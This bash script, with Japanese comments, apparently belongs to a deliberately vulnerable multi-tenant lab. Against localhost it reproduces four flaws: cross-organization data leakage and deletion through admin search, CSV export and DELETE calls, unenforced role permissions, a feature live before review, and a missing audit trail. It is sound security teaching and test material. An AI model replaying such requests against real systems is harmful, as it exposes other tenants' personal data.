#!/usr/bin/env bash
# main ブランチ（脆弱構成）で4つの不備が再現できることを確かめる。
# 期待どおりに再現できなかった場合は、その時点で終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-20940}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

psql_admin() {
  docker compose exec -T db psql -U postgres -d lab_portal -v ON_ERROR_STOP=1 -t -A -c "$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-tenant-authz-lab" and d.get("tenants_seeded")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-tenant-authz-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1] Tenant scope: a user admin's search returns other organizations' blocked addresses ==="
curl -fsS -m 5 -H "Authorization: Bearer tok_alpha_admin" "${BASE_URL}/api/admin/blocked-addresses" > "$TMP_DIR/list.json"
curl -fsS -m 5 -H "Authorization: Bearer tok_alpha_admin" "${BASE_URL}/api/admin/blocked-addresses?q=example.invalid" > "$TMP_DIR/search.json"
curl -fsS -m 5 -H "Authorization: Bearer tok_alpha_admin" "${BASE_URL}/api/admin/blocked-addresses/export.csv?q=example.invalid" > "$TMP_DIR/export.csv"

python3 - "$TMP_DIR/list.json" "$TMP_DIR/search.json" "$TMP_DIR/export.csv" <<'PY'
import csv, json, pathlib, sys

lst = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
srch = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
rows = list(csv.DictReader(pathlib.Path(sys.argv[3]).read_text(encoding="utf-8").splitlines()))

list_ids = [x.get("block_id") for x in lst.get("items", [])]
if list_ids != [101, 102, 103]:
    sys.exit(f"FAIL: plain list should show only org_alpha rows on main too, got {list_ids}")

search_ids = [x.get("block_id") for x in srch.get("items", [])]
if search_ids != [101, 102, 103, 201, 202, 203, 301, 302]:
    sys.exit(f"FAIL: expected search to leak all 8 rows across 3 organizations on main, got {search_ids}")

csv_ids = [int(r["block_id"]) for r in rows]
if csv_ids != [101, 102, 103, 201, 202, 203, 301, 302] or "misaki.ito@example.invalid" not in {r["email"] for r in rows}:
    sys.exit(f"FAIL: expected CSV download to leak other organizations' rows on main, got {csv_ids}")

print("REPRODUCED [1a]: plain list = own 3 rows, but search (q=example.invalid) and CSV download returned 8 rows incl. org_bravo / org_charlie.")
PY

code="$(curl -s -o "$TMP_DIR/del203.json" -w '%{http_code}' -m 5 -X DELETE -H "Authorization: Bearer tok_alpha_admin" "${BASE_URL}/api/admin/blocked-addresses/203")"
remaining="$(psql_admin "SELECT count(*) FROM blocked_addresses WHERE block_id = 203;")"
# 演習を繰り返せるよう、削除された架空行を元に戻す
psql_admin "INSERT INTO blocked_addresses (block_id, tenant_id, member_id, email, bounce_reason, blocked_at) VALUES (203, 2, 7, 'aya.nakamura@example.invalid', 'user_unknown', '2025-08-19 09:00:00+09') ON CONFLICT (block_id) DO NOTHING;" > /dev/null
if [[ "$code" != "200" || "$remaining" != "0" ]]; then
  echo "FAIL: expected org_alpha admin to delete org_bravo row 203 on main (http=${code}, remaining=${remaining})" >&2
  exit 1
fi
echo "REPRODUCED [1b]: org_alpha admin deleted org_bravo's row 203 (http=200). Row restored for re-runs."

echo "=== [2] Operation permissions: the role/operation table is defined but not enforced ==="
code_member="$(curl -s -o "$TMP_DIR/member_list.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer tok_alpha_member" "${BASE_URL}/api/admin/blocked-addresses")"
code_staff_dl="$(curl -s -o "$TMP_DIR/staff_dl.csv" -w '%{http_code}' -m 5 -H "Authorization: Bearer tok_alpha_staff" "${BASE_URL}/api/admin/blocked-addresses/export.csv")"
member_perm="$(psql_admin "SELECT count(*) FROM role_permissions WHERE role = 'member';")"
staff_dl_perm="$(psql_admin "SELECT can_download FROM role_permissions WHERE role = 'org_staff' AND feature_key = 'blocked_address_search';")"
if [[ "$code_member" != "200" ]] || ! grep -q "taro.yamada@example.invalid" "$TMP_DIR/member_list.json"; then
  echo "FAIL: expected a plain member account to read the admin list on main (http=${code_member})" >&2
  exit 1
fi
if [[ "$code_staff_dl" != "200" ]] || ! grep -q "hanako.sato@example.invalid" "$TMP_DIR/staff_dl.csv"; then
  echo "FAIL: expected org_staff to download CSV on main (http=${code_staff_dl})" >&2
  exit 1
fi
if [[ "$member_perm" != "0" || "$staff_dl_perm" != "f" ]]; then
  echo "FAIL: unexpected role_permissions seed (member rows=${member_perm}, org_staff can_download=${staff_dl_perm})" >&2
  exit 1
fi
echo "REPRODUCED [2]: member (no permission rows) read the admin list, org_staff (can_download=false) downloaded CSV."

echo "=== [3] Release gate: a feature still 'pending' owner review is live ==="
review="$(psql_admin "SELECT owner_review_status FROM feature_releases WHERE feature_key = 'member_bulk_export';")"
code_exp="$(curl -s -o "$TMP_DIR/members.csv" -w '%{http_code}' -m 5 -H "Authorization: Bearer tok_alpha_admin" "${BASE_URL}/api/admin/member-export")"
if [[ "$review" != "pending" ]]; then
  echo "FAIL: expected member_bulk_export to be pending owner review, got ${review}" >&2
  exit 1
fi
if [[ "$code_exp" != "200" ]] || ! grep -q "090-0000-0031" "$TMP_DIR/members.csv"; then
  echo "FAIL: expected pending member_bulk_export to be live on main (http=${code_exp})" >&2
  exit 1
fi
echo "REPRODUCED [3]: member_bulk_export (owner_review_status=pending) returned members CSV incl. another org's phone number."

echo "=== [4] Audit trail: none of the requests above left a record ==="
logs="$(psql_admin "SELECT count(*) FROM admin_access_logs;")"
if [[ "$logs" != "0" ]]; then
  echo "FAIL: expected admin_access_logs to stay empty on main, got ${logs}" >&2
  exit 1
fi
echo "REPRODUCED [4]: admin_access_logs rows = 0 (cross-org search, download, deletion are untraceable)."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
